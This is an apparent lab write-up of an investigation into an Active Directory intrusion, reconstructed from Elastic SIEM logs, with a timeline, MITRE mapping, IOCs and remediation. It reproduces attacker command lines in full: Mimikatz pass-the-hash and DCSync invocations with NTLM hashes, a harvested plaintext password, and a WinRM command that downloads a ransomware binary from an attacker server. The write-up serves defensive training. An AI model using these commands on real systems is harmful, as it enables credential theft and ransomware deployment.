# Incident Investigation Report
## Project Storm 3 — SIEM Threat Hunting, Active Directory Compromise & Ransomware Staging

---

| Field                  | Details                                                                   |
|------------------------|---------------------------------------------------------------------------|
| **Report Title**       | Storm 3 – Enterprise Active Directory Compromise & Ransomware Staging     |
| **Incident ID**        | STORM3-2026-001                                                           |
| **Report Date**        | December 2026                                                             |
| **Investigator**       | Viet Tai                                                                  |
| **Classification**     | Confidential – Internal Use Only                                          |
| **Platform**           | Virtual Environment                                                       |
| **Target Company**     | Quick Logistics LLC (`quicklogistics.org`)                                |
| **Initial Victim**     | Evan Hutchinson — CEO (`evan.hutchinson`)                                 |
| **Threat Group**       | Storm                                                                     |

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Environment & Tools](#2-environment--tools)
3. [Investigation Methodology](#3-investigation-methodology)
4. [Findings & Evidence](#4-findings--evidence)
   - 4.1 [Initial Access & Stage 1 Payload Execution](#41-initial-access--stage-1-payload-execution)
   - 4.2 [Persistence & C2 Communication Analysis](#42-persistence--c2-communication-analysis)
   - 4.3 [Privilege Escalation & Credential Dumping](#43-privilege-escalation--credential-dumping)
   - 4.4 [Lateral Movement & Domain Controller Compromise (DCSync)](#44-lateral-movement--domain-controller-compromise-dcsync)
   - 4.5 [Ransomware Staging](#45-ransomware-staging)
5. [Attack Timeline](#5-attack-timeline)
6. [MITRE ATT&CK Mapping](#6-mitre-attck-mapping)
7. [Indicators of Compromise (IOCs)](#7-indicators-of-compromise-iocs)
8. [Impact Assessment](#8-impact-assessment)
9. [Recommended Response](#9-recommended-response)
10. [Lessons Learned](#10-lessons-learned)
11. [Cross-Project TTP Comparison (Tempest vs. Storm 1–3)](#11-cross-project-ttp-comparison-tempest-vs-storm-13)

---

## 1. Executive Summary

Following multiple prior compromises by the **Storm** threat group, **Quick Logistics LLC** engaged a Managed Security Service Provider (MSSP) to operate its Security Operations Center (SOC) using **Elastic Stack**. Unknown to the defenders, the adversary had already silently compromised an internal employee account without triggering security alerts and remained dormant, waiting to escalate their access.

Leveraging this internal email access, the threat actor launched a spearphishing attack directly targeting the CEO, **Evan Hutchinson** (`evan.hutchinson`). Although Evan found the email suspicious, he still opened the attached ISO-packaged lure (`ProjectFinancialSummary_Q3.pdf`), which mounted as drive `D:` and contained an HTML payload alongside a malicious DLL disguised as `review.dat`. Seeing no visible activity, Evan reported the email to the security team.

A forensic investigation in **Elastic Stack** (`winlogbeat-*`, 28,302 events between August 29 and August 30, 2023) revealed a full-scale Active Directory intrusion. The Stage 1 payload staged `D:\review.dat` into the user's temporary directory via `xcopy.exe`, executed its `DllRegisterServer` export via `rundll32.exe`, and established daily persistence through a scheduled task named `Review`. It then initiated an HTTP command-and-control (C2) channel to `cdn[.]bananapeelparty[.]net` (`165.232.170.151:80`) using multi-layer Base64 and UTF-16LE encoded PowerShell.

After bypassing User Account Control (UAC) via `fodhelper.exe`, the attacker downloaded **Mimikatz** from GitHub, extracted NTLM hashes, and performed **Pass-the-Hash (PtH)** as `itadmin`. The attacker then enumerated remote SMB shares on `WKSTN-1327.quicklogistics.org`, uncovered plaintext credentials (`QUICKLOGISTICS\allan.smith:Tr!ckyP@ssw0rd987`) inside `IT_Automation.ps1`, and moved laterally via **WinRM** (`wsmprovhost.exe`). From `WKSTN-1327`, the attacker dumped the Domain `administrator` hash, pivoted to the **Domain Controller**, and executed a **DCSync** attack (`lsadump::dcsync`) against both `administrator` and `backupda`. Finally, the adversary used compromised administrative credentials to remotely download a ransomware binary (`ransomboogey.exe`) onto `WKSTN-0051.quicklogistics.org`.

**Conclusion:** The `quicklogistics.org` Active Directory domain suffered a complete compromise—culminating in Domain Admin takeover, DCSync credential theft, and imminent ransomware deployment. Immediate domain-wide containment, KRBTGT double reset, credential rotation, and host isolation are critical.

---

## 2. Environment & Tools

### 2.1 Incident Environment

| Item                   | Details                                                                   |
|------------------------|---------------------------------------------------------------------------|
| **Target Organisation**| Quick Logistics LLC (`quicklogistics.org` / `QUICKLOGISTICS`)             |
| **Initial Victim**     | Evan Hutchinson (`evan.hutchinson` — CEO workstation)                     |
| **Lateral Hosts**      | `WKSTN-1327.quicklogistics.org`, `WKSTN-0051.quicklogistics.org`, Domain Controller |
| **Compromised Accounts**| `evan.hutchinson`, `itadmin`, `allan.smith`, `administrator`, `backupda` |
| **Incident Window**    | August 29 – August 30, 2023                                               |
| **Telemetry Volume**   | 28,302 events in `winlogbeat-*` index                                     |

### 2.2 Tools Used

| Tool                       | Purpose                                                                                      |
|----------------------------|----------------------------------------------------------------------------------------------|
| **Elastic Stack (Kibana)** | Primary SIEM platform used to filter, search, and correlate `winlogbeat-*` telemetry logs    |
| **CyberChef**              | Multi-stage decoding of Base64 and UTF-16LE PowerShell payloads to uncover C2 infrastructure |
| **External Research**      | Validating Windows LOLBIN behaviour (`fodhelper.exe`, `rundll32.exe`) and offensive tooling (`Mimikatz`) |

---

## 3. Investigation Methodology

The investigation followed a SIEM-driven, chronological threat-hunting workflow in **Elastic Stack**:

1. **Scope Narrowing:** Filtered the `winlogbeat-*` index by the suspected incident timeframe (**August 29–30, 2023**), yielding **28,302 events**.
2. **Initial Access & Staging Triage:** Searched process command lines associated with `evan.hutchinson` and the HTML/ISO attachment (`ProjectFinancialSummary_Q3`) to identify the initial PID (`6392`), then pivoted on `process.parent.pid` to capture file staging (`xcopy.exe`), DLL execution (`rundll32.exe`), and persistence (`Register-ScheduledTask`).
3. **DNS & Encoded C2 Analysis:** Filtered Sysmon **Event ID 22** (DNS Query) to isolate anomalous PowerShell DNS activity (`powershell.exe` PID `6160`), traced spawned processes (`cmd.exe` PID `4896`), and decoded nested Base64/UTF-16LE commands in **CyberChef**.
4. **Privilege Escalation & Credential Access:** Pivoted on `rundll32.exe` (PID `4672`) and `powershell.exe` (PID `6160`) to uncover UAC bypass (`fodhelper.exe`), Mimikatz download, and Pass-the-Hash commands.
5. **Lateral Movement & Domain Impact Tracking:** Followed compromised accounts (`itadmin`, `allan.smith`, `administrator`) across workstations (`WKSTN-1327`, Domain Controller, `WKSTN-0051`) to reconstruct SMB enumeration, WinRM execution, DCSync dumping, and ransomware staging.

---

## 4. Findings & Evidence

### 4.1 Initial Access & Stage 1 Payload Execution

#### Q1 — PID of the Process Executing the Stage 1 Payload

**Method:** Following the CEO's phishing report, the security team located `ProjectFinancialSummary_Q3.pdf` (an ISO container) in Evan Hutchinson's Downloads folder, containing an HTML file of the same name alongside `review.dat`. In Kibana (`winlogbeat-*`, scoped to August 29–30, 2023), logs were filtered by the attachment filename / `.html` extension and `user.name: evan.hutchinson`.

**Finding:** The `process.command_line` field confirmed execution of the malicious HTML payload under user `evan.hutchinson` with Process ID **`6392`**.

> **Answer Q1:** `6392`

> 📁 **Evidence:** `Evidence/Q1_Malicious_email.png`, `Evidence/Q1_Download_folder_victim.png`, `Evidence/Q1_File_inside_payload.png`, `Evidence/Q1_Filter_by_timestamp.png`, `Evidence/Q1_Kibana_file_name.png`

---

#### Q2 — Full Command-Line Value Implanting `review.dat`

**Method:** Pivoted in Kibana using `process.parent.pid: "6392"` to inspect child processes spawned by the Stage 1 payload.

**Finding:** At `23:51:16.738`, the Stage 1 process invoked `xcopy.exe` to copy `review.dat` from the mounted ISO drive (`D:`) to the victim's local `Temp` directory:

```cmd
"C:\Windows\System32\xcopy.exe" /s /i /e /h D:\review.dat C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat
```

**Command breakdown:**
This command uses a legitimate Windows utility (`xcopy.exe`) to **copy a hidden or disguised payload (`review.dat`) from an external/mounted drive (`D:`) into a local user's temporary folder**, a common technique used in malware staging and execution:
- **`C:\Windows\System32\xcopy.exe`**: Runs the built-in Windows extended copy command. Attackers use legitimate system binaries ("Living off the Land") to bypass basic security blocks.
- **`/s`**: Copies directories and subdirectories, unless they are empty.
- **`/i`**: If the destination does not exist and more than one file is being copied, assumes the destination must be a directory (prevents `xcopy` from pausing to ask a user prompt).
- **`/e`**: Copies all subdirectories, even if they are empty.
- **`/h`**: Copies hidden and system files, which standard copy commands ignore.
- **`D:\review.dat`**: The source payload file on the mounted ISO drive.
- **`C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat`**: The destination path inside the targeted user's `Temp` directory.

> **Answer Q2:** `"C:\Windows\System32\xcopy.exe" /s /i /e /h D:\review.dat C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat`

> 📁 **Evidence:** `Evidence/Q2_Parent_PID_6392.png`

---

#### Q3 — Full Command-Line Value Executing the Implanted File

**Method:** Filtered Kibana logs for `review.dat` under user `evan.hutchinson` and compared timestamps.

**Finding:** Immediately after staging `review.dat` at `23:51:16.738`, the Stage 1 payload executed it at **`23:51:16.771`** using `rundll32.exe` (PID `4672`):

```cmd
"C:\Windows\System32\rundll32.exe" D:\review.dat,DllRegisterServer
```

**Command breakdown:**
This command uses a legitimate Windows utility (`rundll32.exe`) to **execute a malicious DLL disguised as a data file (`review.dat`)**:
- **`C:\Windows\System32\rundll32.exe`**: A built-in Windows tool used to load and run Dynamic Link Libraries (DLLs). Attackers abuse it ("Living off the Land") to proxy malicious code execution under a trusted process name.
- **`DllRegisterServer`**: Tells `rundll32.exe` which specific exported function inside the DLL to run. Attackers commonly place their main payload inside `DllRegisterServer` so it triggers immediately upon loading.

> **Answer Q3:** `"C:\Windows\System32\rundll32.exe" D:\review.dat,DllRegisterServer`

> 📁 **Evidence:** `Evidence/Q3_Review_dat_executed.png`

---

### 4.2 Persistence & C2 Communication Analysis

#### Q4 — Scheduled Task Created for Persistence

**Method:** Reviewed PowerShell command lines returned under the `review.dat` / `evan.hutchinson` filter.

**Finding:** The Stage 1 script executed PowerShell to register a daily scheduled task named **`Review`**:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" $A = New-ScheduledTaskAction -Execute 'rundll32.exe' -Argument 'C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat,DllRegisterServer'; $T = New-ScheduledTaskTrigger -Daily -At 06:00; $S = New-ScheduledTaskSettingsSet; $P = New-ScheduledTaskPrincipal $env:username; $D = New-ScheduledTask -Action $A -Trigger $T -Principal $P -Settings $S; Register-ScheduledTask Review -InputObject $D -Force;
```

**Command summary:**
- **Task name:** `Review`
- **Trigger:** Runs daily at **06:00 AM** (`-Daily -At 06:00`).
- **Action:** Uses `rundll32.exe` to execute the `DllRegisterServer` export inside the copied payload (`C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat`).
- **User context:** Runs under the current logged-in user (`$env:username`).

> **Answer Q4:** `Review`

> 📁 **Evidence:** `Evidence/Q4_Scheduled_task_name.png`

---

#### Q5 — C2 IP Address and Port

**Method:** Filtered Sysmon **Event ID 22** (DNS Query) in `winlogbeat-*` to detect suspicious domain lookups. Observing `powershell.exe` (PID `6160`) issuing DNS queries, the investigation pivoted on PID `6160`, discovering it spawned `cmd.exe` (PID `4896`) with a lengthy Base64-encoded command in `process.parent.command_line`.

Using **CyberChef**, the outer payload was decoded via **From Base64** combined with **Decode Text (UTF-16LE)** (standard for PowerShell `-EncodedCommand`). This uncovered a nested `FromBase64String` block, which was decoded a second time to reveal the C2 domain **`cdn[.]bananapeelparty[.]net`** and port **`80`**. Filtering Event ID 22 by this domain yielded `QueryResults: ::ffff:165.232.170.151` (IPv4-mapped IPv6 prefix `::ffff:` pointing to IPv4 `165.232.170.151`).

| Item        | Value                           |
|-------------|---------------------------------|
| C2 Domain   | `cdn[.]bananapeelparty[.]net`   |
| C2 IP:Port  | `165.232.170.151:80`            |

> **Answer Q5:** `165.232.170.151:80`

> 📁 **Evidence:** `Evidence/Q5_Filter_DNS_22.png`, `Evidence/Q5_Filter_PPID_6160.png`, `Evidence/Q5_Cyberchef_base64_utf16.png`, `Evidence/Q5_Cyberchef_base64_utf16_part2.png`, `Evidence/Q5_Decode_base64_c2_domain.png`, `Evidence/Q5_Get_ip_c2_domain.png`

---

### 4.3 Privilege Escalation & Credential Dumping

#### Q6 — Process Abused for UAC Bypass

**Method:** Knowing `rundll32.exe` ran under PID `4672`, Kibana logs were filtered by `user.name: evan.hutchinson` and `process.parent.pid: 4672` to trace privilege escalation activity.

**Finding:** `rundll32.exe` (PID `4672`) spawned **`fodhelper.exe`**, a legitimate built-in Windows Features on Demand helper binary frequently abused to bypass User Account Control (UAC) via registry hijacking. `fodhelper.exe` subsequently spawned an elevated `powershell.exe` process to establish registry-based persistence.

> **Answer Q6:** `fodhelper.exe`

> 📁 **Evidence:** `Evidence/Q6_Rundll32_4672.png`, `Evidence/Q6_Powershell_7116.png`

---

#### Q7 — GitHub URL Used to Download Credential-Dumping Tool

**Method:** Filtered Kibana telemetry by the malicious `powershell.exe` PID `6160` to inspect post-escalation commands.

**Finding:** The attacker downloaded **Mimikatz** (authored by `gentilkiwi`) directly from GitHub:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "iwr https[://]github[.]com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip -outfile mimi.zip"
```

**Command breakdown:**
- **`powershell.exe -c "..."`**: Executes the enclosed PowerShell command string inline.
- **`iwr` (`Invoke-WebRequest`)**: Downloads the Mimikatz release archive directly from GitHub.
- **`-outfile mimi.zip`**: Saves the downloaded archive locally as `mimi.zip` for extraction and execution.

> **Answer Q7:** `https[:]//github[.]com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip`

> 📁 **Evidence:** `Evidence/Q7_Mikizat_github_tool.png`

---

#### Q8 — Compromised Credentials Used for Pass-the-Hash

**Method:** Continued analysing commands associated with PID `6160` and Mimikatz execution.

**Finding:** After dumping local credentials, the attacker executed a **Pass-the-Hash (PtH)** attack using the NTLM hash of `itadmin`:

```cmd
"C:\Windows\Temp\m\x64\mimi\x64\mimikatz.exe" "sekurlsa::pth /user:itadmin /domain:QUICKLOGISTICS /ntlm:F84769D250EB95EB2D7D8B4A1C5613F2 /run:powershell.exe" exit
```

**Command breakdown:**
- **`sekurlsa::pth`**: Mimikatz Pass-the-Hash module that injects an NTLM hash into LSASS to authenticate without knowing the plaintext password.
- **`/user:itadmin /domain:QUICKLOGISTICS`**: Specifies the target account and domain to impersonate.
- **`/ntlm:F84769D250EB95EB2D7D8B4A1C5613F2`**: Supplies the stolen NTLM hash of `itadmin`.
- **`/run:powershell.exe`**: Launches a new PowerShell session running under `itadmin`'s security context, then immediately exits Mimikatz (`exit`).

> **Answer Q8:** `itadmin:F84769D250EB95EB2D7D8B4A1C5613F2`

> 📁 **Evidence:** `Evidence/Q8_Login_itadmin_hash.png`

---

### 4.4 Lateral Movement & Domain Controller Compromise (DCSync)

#### Q9 — Remote Share File Enumerated

**Method:** Continued inspecting commands executed under the newly elevated `itadmin` PowerShell context.

**Finding:** The attacker accessed an administrative SMB share on workstation `WKSTN-1327.quicklogistics.org` and read the contents of **`IT_Automation.ps1`**:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "cat FileSystem::\\WKSTN-1327.quicklogistics.org\ITFiles\IT_Automation.ps1"
```

**Command breakdown:**
- **`cat FileSystem::\\WKSTN-1327.quicklogistics.org\ITFiles\IT_Automation.ps1`**: Uses PowerShell's `FileSystem` provider to read and print the contents of a remote file over SMB without mapping a drive letter.

> **Answer Q9:** `IT_Automation.ps1`

> 📁 **Evidence:** `Evidence/Q9_Access_IT_file.png`

---

#### Q10 — Hardcoded Credentials Discovered & Used for Lateral Movement

**Method:** Tracked subsequent PowerShell activity following the read access to `IT_Automation.ps1`.

**Finding:** `IT_Automation.ps1` contained hardcoded credentials for `QUICKLOGISTICS\allan.smith`. The attacker immediately used them via PowerShell Remoting (`Invoke-Command`) to execute `whoami` on `WKSTN-1327`:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "$credential = (New-Object PSCredential -ArgumentList ( \"QUICKLOGISTICS\allan.smith\", (ConvertTo-SecureString Tr!ckyP@ssw0rd987 -AsPlainText -Force))) ; Invoke-Command -Credential $credential -ComputerName WKSTN-1327 -ScriptBlock {whoami}"
```

**Command breakdown:**
- **`New-Object PSCredential ... ConvertTo-SecureString ... -AsPlainText -Force`**: Programmatically constructs a Windows credential object in memory from the plaintext username (`QUICKLOGISTICS\allan.smith`) and password (`Tr!ckyP@ssw0rd987`).
- **`Invoke-Command -Credential $credential -ComputerName WKSTN-1327 -ScriptBlock {whoami}`**: Uses WinRM (PowerShell Remoting) to remotely authenticate to `WKSTN-1327` and verify execution context via `whoami`.

> **Answer Q10:** `QUICKLOGISTICS\allan.smith:Tr!ckyP@ssw0rd987`

> 📁 **Evidence:** `Evidence/Q10_Alan_leaked_password.png`

---

#### Q11 — Parent Process on the Second Compromised Host

**Method:** Filtered Kibana telemetry by `user.name: allan.smith` to observe how the remote `whoami` script block executed on `WKSTN-1327`.

**Finding:** The remote WinRM session executed under **`wsmprovhost.exe`** (Windows Remote Management Provider Host).

> **Answer Q11:** `wsmprovhost.exe`

> 📁 **Evidence:** `Evidence/Q11_Process_name_wsmprovhost.png`

---

#### Q12 — Domain Administrator NTLM Hash Dumped on `WKSTN-1327`

**Method:** Continued filtering logs under `allan.smith` on `WKSTN-1327` to trace post-exploitation credential theft.

**Finding:** Using a copy of Mimikatz staged in `C:\Users\allan.smith\Documents\mimi\x64\mimikatz.exe`, the attacker dumped credentials on `WKSTN-1327` and launched a Pass-the-Hash session as the domain **`administrator`**:

```cmd
"C:\Users\allan.smith\Documents\mimi\x64\mimikatz.exe" "sekurlsa::pth /user:administrator /domain:QUICKLOGISTICS /ntlm:00f80f2538dcb54e7adc715c0e7091ec /run:powershell.exe" exit
```

**Command breakdown:**
- **`sekurlsa::pth /user:administrator /domain:QUICKLOGISTICS /ntlm:00f80f2538dcb54e7adc715c0e7091ec /run:powershell.exe`**: Performs Pass-the-Hash using the Domain Administrator's NTLM hash (`00f80f2538dcb54e7adc715c0e7091ec`), spawning an elevated PowerShell console with domain-wide administrative privileges.

> **Answer Q12:** `administrator:00f80f2538dcb54e7adc715c0e7091ec`

> 📁 **Evidence:** `Evidence/Q12_Admin_compromise_ntlm.png`

---

#### Q13 — Additional Account Dumped via DCSync

**Method:** Pivoted on `mimikatz` executions after the attacker accessed the Domain Controller.

**Finding:** With Domain Admin access, the attacker executed **DCSync** via Mimikatz to replicate password data directly from Active Directory for both `administrator` and **`backupda`**:

```cmd
"C:\Users\Administrator\Documents\mimi\x64\mimikatz.exe" "lsadump::dcsync /domain:quicklogistics.org /user:backupda" exit
```

**Command breakdown:**
- **`lsadump::dcsync`**: Abuses Directory Replication Service (DRS) protocols to impersonate a Domain Controller and request password hashes directly from Active Directory without touching the DC's disk or LSASS process.
- **`/domain:quicklogistics.org /user:backupda`**: Targets the `backupda` account within the `quicklogistics.org` domain.

> **Answer Q13:** `backupda`

> 📁 **Evidence:** `Evidence/Q13_Dump_dcsync_admin.png`, `Evidence/Q13_Dump_backupda_account.png`

---

### 4.5 Ransomware Staging

#### Q14 — Ransomware Binary Download Link

**Method:** Filtered Kibana telemetry by the compromised administrative accounts `itadmin` and `Administrator` to identify final-stage actions.

**Finding:** Using WinRM (`Invoke-Command`) against `WKSTN-0051.quicklogistics.org`, the attacker staged a ransomware executable named `ransomboogey.exe`:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "Invoke-Command -ComputerName WKSTN-0051.quicklogistics.org -ScriptBlock {iwr http[://]ff[.]sillytechninja[.]io/ransomboogey.exe -outfile C:\Users\itadmin\ransomboogey.exe;}"
```

**Command breakdown:**
- **`Invoke-Command -ComputerName WKSTN-0051.quicklogistics.org -ScriptBlock {...}`**: Executes the enclosed download block remotely on `WKSTN-0051` over WinRM.
- **`iwr http[://]ff[.]sillytechninja[.]io/ransomboogey.exe -outfile C:\Users\itadmin\ransomboogey.exe`**: Downloads the ransomware payload from the attacker's HTTP server and saves it to `C:\Users\itadmin\ransomboogey.exe` in preparation for detonation.

> **Answer Q14:** `http[:]//ff[.]sillytechninja[.]io/ransomboogey[.]exe`

> 📁 **Evidence:** `Evidence/Q14_Download_ransomware_link.png`

---

## 5. Attack Timeline

```
[Pre-Incident]    Storm silently compromises an internal employee email account without triggering alerts.

[Aug 29-30, 2023] Attacker sends internal spearphishing email to CEO Evan Hutchinson
                  └─ Attachment: ProjectFinancialSummary_Q3.pdf (ISO containing HTML lure & review.dat)
                  └─ Evan opens attachment; Stage 1 HTML executes under PID 6392

[23:51:16.738]    PID 6392 invokes xcopy.exe to stage review.dat
                  └─ D:\review.dat → C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat

[23:51:16.771]    PID 6392 executes review.dat via rundll32.exe (PID 4672)
                  └─ "C:\Windows\System32\rundll32.exe" D:\review.dat,DllRegisterServer

[Persistence]     Malicious PowerShell registers Scheduled Task "Review"
                  └─ Runs daily at 06:00 executing review.dat via rundll32.exe

[C2 Beacon]       powershell.exe (PID 6160) spawns cmd.exe (PID 4896) with Base64/UTF-16LE payload
                  └─ Resolves & connects to C2: cdn[.]bananapeelparty[.]net → 165.232.170.151:80 (DNS EID 22)

[Priv. Esc.]      rundll32.exe (PID 4672) spawns fodhelper.exe to bypass UAC
                  └─ Elevated PowerShell establishes registry persistence

[Cred. Dump #1]   PID 6160 downloads Mimikatz (mimi.zip) from GitHub
                  └─ Dumps local credentials & executes Pass-the-Hash as QUICKLOGISTICS\itadmin
                  └─ Hash: F84769D250EB95EB2D7D8B4A1C5613F2

[Discovery]       As itadmin, attacker enumerates remote SMB share on WKSTN-1327
                  └─ Reads \\WKSTN-1327.quicklogistics.org\ITFiles\IT_Automation.ps1
                  └─ Harvests plaintext credentials: QUICKLOGISTICS\allan.smith:Tr!ckyP@ssw0rd987

[Lateral Move]    Attacker runs Invoke-Command via WinRM to WKSTN-1327 as allan.smith
                  └─ Remote execution handled by wsmprovhost.exe

[Cred. Dump #2]   On WKSTN-1327, attacker executes Mimikatz as allan.smith
                  └─ Dumps & performs Pass-the-Hash as QUICKLOGISTICS\administrator
                  └─ Hash: 00f80f2538dcb54e7adc715c0e7091ec

[DC Compromise]   Attacker pivots to Domain Controller & runs Mimikatz DCSync
                  └─ Dumps hashes for administrator and backupda (quicklogistics.org)

[Impact Staging]  Attacker uses Invoke-Command to stage ransomware on WKSTN-0051
                  └─ Downloads http[:]//ff[.]sillytechninja[.]io/ransomboogey[.]exe
                  └─ Saved to C:\Users\itadmin\ransomboogey.exe
```

---

## 6. MITRE ATT&CK Mapping

| Tactic               | Technique ID | Technique Name                                              | Evidence / Tool                                                  |
|----------------------|--------------|-------------------------------------------------------------|------------------------------------------------------------------|
| Initial Access       | T1566.001    | Phishing: Spearphishing Attachment                          | ISO/HTML lure sent via compromised internal email to CEO         |
| Execution            | T1204.002    | User Execution: Malicious File                              | CEO opened `ProjectFinancialSummary_Q3.pdf` ISO                  |
| Execution            | T1059.001    | Command and Scripting Interpreter: PowerShell               | Encoded C2, Scheduled Task, `Invoke-Command`, `iwr`              |
| Persistence          | T1053.005    | Scheduled Task/Job: Scheduled Task                          | `Register-ScheduledTask Review` (Daily at 06:00)                 |
| Privilege Escalation | T1548.002    | Abuse Elevation Control Mechanism: Bypass UAC               | `fodhelper.exe` spawning elevated PowerShell                     |
| Defense Evasion      | T1218.011    | System Binary Proxy Execution: Rundll32                     | `rundll32.exe D:\review.dat,DllRegisterServer`                   |
| Defense Evasion      | T1553.005    | Subvert Trust Controls: Mark-of-the-Web Bypass              | ISO container (`D:\review.dat`) bypassing browser MOTW           |
| Defense Evasion      | T1027        | Obfuscated Files or Information                             | Nested Base64 + UTF-16LE PowerShell payloads                     |
| Credential Access    | T1003.001    | OS Credential Dumping: LSASS Memory                         | Mimikatz extracting `itadmin` and `administrator` NTLM hashes    |
| Credential Access    | T1003.006    | OS Credential Dumping: DCSync                               | `lsadump::dcsync` dumping `administrator` and `backupda`         |
| Credential Access    | T1552.001    | Unsecured Credentials: Credentials in Files                 | Hardcoded `allan.smith` password in `IT_Automation.ps1`          |
| Discovery            | T1135        | Network Share Discovery                                     | Enumerating `\\WKSTN-1327.quicklogistics.org\ITFiles`            |
| Lateral Movement     | T1550.002    | Use Alternate Authentication Material: Pass the Hash        | Mimikatz `sekurlsa::pth` (`itadmin`, `administrator`)            |
| Lateral Movement     | T1021.006    | Remote Services: Windows Remote Management (WinRM)          | `Invoke-Command` spawning `wsmprovhost.exe` on `WKSTN-1327`      |
| Command & Control    | T1071.001    | Application Layer Protocol: Web Protocols (HTTP)            | HTTP C2 to `cdn[.]bananapeelparty[.]net` (`165.232.170.151:80`)  |
| Impact               | T1486        | Data Encrypted for Impact (Ransomware Staging)              | Staging `ransomboogey.exe` on `WKSTN-0051`                       |

---

## 7. Indicators of Compromise (IOCs)

> **Note:** All URLs and domains are defanged (`[.]` / `[:]`). All IOCs originate from a controlled TryHackMe lab environment for educational purposes.

### Network IOCs

| Indicator Type | Value                                                                                        | Role                                   |
|----------------|----------------------------------------------------------------------------------------------|----------------------------------------|
| Domain         | `cdn[.]bananapeelparty[.]net`                                                                | HTTP C2 server domain                  |
| IP & Port      | `165.232.170.151:80`                                                                         | Resolved C2 server IP & port           |
| URL (Tool)     | `https[:]//github[.]com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip` | Mimikatz download source           |
| URL (Impact)   | `http[:]//ff[.]sillytechninja[.]io/ransomboogey[.]exe`                                       | Ransomware binary download URL         |

### Host-Based & Credential IOCs

| Indicator Type   | Value                                                                      | Role                                      |
|------------------|----------------------------------------------------------------------------|-------------------------------------------|
| Attachment       | `ProjectFinancialSummary_Q3.pdf` (ISO)                                     | Initial spearphishing payload container   |
| Staged DLL       | `D:\review.dat` / `C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat`      | Malicious DLL executed via `rundll32.exe` |
| Scheduled Task   | `Review` (Daily at `06:00`)                                                | Persistence task executing `review.dat`   |
| Tool Path        | `C:\Windows\Temp\m\x64\mimi\x64\mimikatz.exe`                              | Mimikatz on CEO workstation               |
| Tool Path        | `C:\Users\allan.smith\Documents\mimi\x64\mimikatz.exe`                     | Mimikatz on `WKSTN-1327`                  |
| Ransomware Path  | `C:\Users\itadmin\ransomboogey.exe` (on `WKSTN-0051`)                      | Staged ransomware executable              |
| Compromised Hash | `itadmin:F84769D250EB95EB2D7D8B4A1C5613F2`                                 | NTLM hash used for PtH                    |
| Compromised Cred | `QUICKLOGISTICS\allan.smith:Tr!ckyP@ssw0rd987`                             | Harvested from `IT_Automation.ps1`        |
| Compromised Hash | `administrator:00f80f2538dcb54e7adc715c0e7091ec`                           | Domain Admin NTLM hash used for PtH       |
| DCSync Targets   | `administrator`, `backupda`                                                | Accounts replicated from Domain Controller|

---

## 8. Impact Assessment

| Impact Category     | Assessment                                                                                                    |
|---------------------|---------------------------------------------------------------------------------------------------------------|
| **Confidentiality** | **CRITICAL** — Domain-wide Active Directory compromise via **DCSync** exposed password hashes for `administrator`, `backupda`, and potentially the entire domain directory, along with sensitive IT automation scripts (`IT_Automation.ps1`). |
| **Integrity**       | **CRITICAL** — Multiple endpoints (`EVAN` workstation, `WKSTN-1327`, Domain Controller, `WKSTN-0051`) were compromised with scheduled tasks, registry UAC bypass artefacts, Mimikatz binaries, and staged ransomware. |
| **Availability**    | **CRITICAL (Imminent)** — The attacker successfully staged `ransomboogey.exe` on `WKSTN-0051` using Domain Admin privileges, indicating imminent domain-wide ransomware encryption if not immediately contained. |
| **Scope**           | **Domain-Wide** — Initial compromise on the CEO's workstation escalated through `WKSTN-1327` to the **Domain Controller** and `WKSTN-0051`. |

---

## 9. Recommended Response

### Immediate Containment

- **Network Isolation:** Immediately isolate the CEO's workstation, `WKSTN-1327`, `WKSTN-0051`, and restrict WinRM (`5985/5986`) and SMB (`445`) laterally across workstations.
- **Block External C2 & Staging Infrastructure:** Block `cdn[.]bananapeelparty[.]net`, `165.232.170.151`, and `ff[.]sillytechninja[.]io` at the firewall, proxy, and DNS sinkhole.
- **Account Lockdown:** Disable and reset passwords for all confirmed compromised accounts (`evan.hutchinson`, `itadmin`, `allan.smith`, `backupda`, `administrator`) and audit the initially compromised internal email account used to phish the CEO.
- **KRBTGT Double Reset:** Because **DCSync** was executed against the Domain Controller, perform a **double reset of the `krbtgt` account password** (spaced at least 10 hours apart) and rotate **all domain user and service account passwords** to invalidate any forged Golden Tickets.

### Eradication

- **Remove Malicious Artefacts:** Delete `review.dat`, `mimi.zip` / `mimikatz.exe` folders, and `C:\Users\itadmin\ransomboogey.exe` across all affected endpoints.
- **Remove Persistence:** Delete the `Review` scheduled task (`schtasks /Delete /TN Review /F`) and revert UAC bypass registry modifications (`HKCU\Software\Classes\ms-settings\Shell\Open\command`) created by `fodhelper.exe`.
- **Purge Phishing Lure:** Search and purge `ProjectFinancialSummary_Q3.pdf` (ISO) across all corporate mailboxes.

### Recovery

- **Rebuild Compromised Systems:** Re-image affected endpoints (`EVAN` workstation, `WKSTN-1327`, `WKSTN-0051`) from trusted golden images and audit Domain Controller integrity.
- **Verify Backups:** Ensure offline, immutable backups are clean and unaffected by `backupda` account compromise before restoring any systems.
- **Secrets Remediation:** Remove hardcoded credentials from `IT_Automation.ps1` and migrate administrative automation to a secure secrets vault or Group Managed Service Accounts (gMSA).

---

## 10. Lessons Learned

### Detection Opportunities

| Threat Behaviour                    | Elastic / SIEM Detection Rule Opportunity                                                                        |
|-------------------------------------|------------------------------------------------------------------------------------------------------------------|
| ISO Mounting & `xcopy` / `rundll32` | Alert on `rundll32.exe` executing non-`.dll` extensions (`.dat`) or binaries from `Temp` / mounted ISO drives (`D:\`). |
